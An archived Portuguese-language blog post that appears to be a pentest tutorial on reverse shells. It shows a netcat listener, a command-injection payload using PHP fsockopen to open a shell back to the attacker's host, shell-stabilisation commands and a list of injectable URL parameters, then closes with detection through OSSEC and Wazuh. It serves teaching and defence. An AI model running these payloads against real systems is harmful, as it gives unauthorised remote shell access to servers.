# Reverse Shell

- **Source URL:** https://medium.com/@correa-sergio/reverse-shell-estudo-pr%C3%A1tico-para-entusiastas-e-profissionais-de-seguran%C3%A7a-cd83585f103d?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250821172554/https://medium.com/@correa-sergio/reverse-shell-estudo-pr%C3%A1tico-para-entusiastas-e-profissionais-de-seguran%C3%A7a-cd83585f103d
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9684 (id 9684)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Reverse Shell: Estudo prático para Entusiastas e Profissionais de Segurança

Olá!

Neste *post*, compartilho uma experiência prática adquirida durante a realização de *Pentests*, com foco em uma técnica específica chamada *reverse shell*. De forma simplificada, esse método é utilizado para estabelecer uma conexão remota entre o sistema alvo e o do atacante, onde serão realizadas as análises.

Achou confuso esse conceito inicial? Calma! Imagine o seguinte: ao invés do atacante se conectar diretamente ao servidor, é o servidor remoto que inicia a conexão com o atacante, devolvendo uma *shell* válida. Esse formato é amplamente utilizado em testes de penetração e em ambientes de *CTF* (*Capture The Flag*) para simular ataques reais, em que *firewalls* e políticas de segurança frequentemente bloqueiam conexões de entrada, mas são menos rigorosos com conexões de saída.

Esse é um ponto importante: na maioria dos casos, os administradores de sistemas concentram esforços na implementação de bloqueios voltados para conexões de entrada. Embora esse princípio pareça básico, é um fator importante para a compreensão e criação de suas políticas de segurança visando melhorias para o ambiente.

Ao longo deste artigo, abordaremos os conceitos fundamentais do *reverse shell*, explorando seu funcionamento prático, os contextos em que ele é utilizado e as estratégias das equipes de defesa para monitorar, mitigar e prevenir esse tipo de acesso.

Inicialmente, será necessário abrir uma porta em nosso ambiente para o recebimento da conexão. Para isso, em nosso exemplo, será utilizado o comando *nc* (*Netcat*).

O *Netcat* é uma ferramenta versátil para operações de rede, como transferência de arquivos, depuração e exploração de portas. Ele permite criar conexões TCP/UDP para o envio e o recebimento de dados, sendo amplamente utilizado em diagnósticos e testes de segurança.

Sua simplicidade e flexibilidade fazem dele um ‘canivete suíço’ indispensável para administradores de sistemas e *pentesters*.

`sudo nc -lvnp 9001`
Conforme mostrado na imagem abaixo, nosso ambiente está escutando na porta 9001. Em ambientes produtivos, esse acesso pode ser bloqueado devido à implementação de mecanismos de defesa. No entanto, podemos utilizar a porta 443 para essa finalidade, por exemplo.

Para este exemplo prático, utilizaremos uma aplicação em ambiente controlado que permite a execução de comandos arbitrários do sistema operacional por invasores no servidor que hospeda o serviço.

Após a análise do código e a detecção do campo vulnerável, podemos prosseguir com a inserção de dados simples. Como dica, você pode acessar outro [*post*](/@correa-sergio/explorando-o-command-injection-dvwa-39becdc6a604) no qual explico essa vulnerabilidade em mais detalhes durante um desafio prático.

`127.0.0.1 ; php -r '$sock=fsockopen("192.168.0.16",9001);exec("sh <&3 >&3 2>&3");'`
Como mostrado na imagem abaixo, o comando *ping* foi executado com sucesso por meio da aplicação. Após isso, nenhum dado foi exibido na tela. No entanto, a aplicação continua carregando, o que indica um bom sinal.

Em uma análise rápida utilizando o *tcpdump*, podemos verificar que a comunicação com o nosso ambiente foi estabelecida com sucesso.

```
20:34:31.258570 enp0s3 In  IP 192.168.0.17.39502 > 192.168.0.16.9001: Flags [S]
20:34:31.258685 enp0s3 Out IP 192.168.0.16.9001 > 192.168.0.17.39502: Flags [S.]
20:34:31.259040 enp0s3 In  IP 192.168.0.17.39502 > 192.168.0.16.9001: Flags [.]
[...]
```
Desta forma, retornando à nossa primeira *shell*, que estava escutando na porta 9001, podemos validar o recebimento da conexão originada do ambiente alvo e começar a executar comandos no sistema. Como pode ser visto na imagem abaixo:

Para te auxiliar em desafios de *CTF* (*Capture the Flag*), listei abaixo alguns exemplos de parâmetros que podem estar sujeitos a injeções de código ou a vulnerabilidades RCE semelhantes:

- ?cmd={payload}
- ?exec={payload}
- ?command={payload}
- ?ping={payload}
- ?query={payload}
- ?code={payload}
- ?func={payload}

Um ponto importante a observar: nossa *shell* está em um estado simples, permitindo que trabalhemos na sua estabilização e no aprimoramento de sua funcionalidade durante o uso.

`script -qc /bin/bash /dev/null`
Essa implementação básica também pode ser realizada com outros métodos, como *Python*. Por ora, o objetivo é apenas facilitar a visualização do ambiente, e não realizar uma estabilização completa.

`python -c 'import pty; pty.spawn("/bin/bash")'`
Como pode ser observado na imagem abaixo, após a implementação das métricas informadas anteriormente, a *shell* passou a exibir informações mais detalhadas para nossa atuação, como o nome do usuário e o nome do container.

Um ponto importante a ser considerado é a linguagem de programação utilizada na aplicação e os binários disponíveis no ambiente. Além disso, é fundamental verificar se o *shell* está devidamente listado no arquivo */etc/shells*.

Até o momento, exploramos de forma prática uma aplicação vulnerável.

No entanto, é importante destacar a necessidade de implementar métricas voltadas tanto para o código quanto para o ambiente. Além disso, vale ressaltar a importância de criar um monitoramento eficaz dos eventos, embora esta não seja a única medida recomendada, conforme já mencionado.

Nesse contexto, o [*OSSEC*](https://www.ossec.net/), um sistema *HIDS* (Host-based Intrusion Detection System), se destaca como uma solução eficaz.

A integração com o [*Wazuh*](https://wazuh.com) expande as funcionalidades, adicionando recursos avançados, como visualização em *dashboards* e suporte à conformidade regulatória.

Essa combinação proporciona um monitoramento centralizado, eficiente e alinhado às demandas de ambientes corporativos.

Existem alguns arquivos importantes no ambiente para a implementação. Embora não seja o foco deste estudo detalhar todas as configurações e parâmetros necessários, acredito que seja relevante mencionar os seguintes:

- /var/ossec/etc/ossec.conf
- /etc/audit/rules.d/audit.rules

Para verificar as atividades ocorridas no ambiente, acesse o painel do *Wazuh* e navegue até a seção “Eventos”, onde será possível visualizar os alertas, semelhantes à imagem ilustrada abaixo.

Neste estudo prático, revisamos alguns conceitos importantes relacionados a vulnerabilidades em aplicações *WEB*, com o objetivo de obter acesso ao ambiente por meio de um ponto falho. Buscamos compreender seu funcionamento e explorar metodologias para a detecção, utilizando ferramentas de monitoramento e segurança, como o *OSSEC* e o *Wazuh*.

Vale destacar que outros métodos também poderiam ser aplicados para alcançar resultados semelhantes.

Bons estudos e até, quem sabe, nosso próximo *post*!
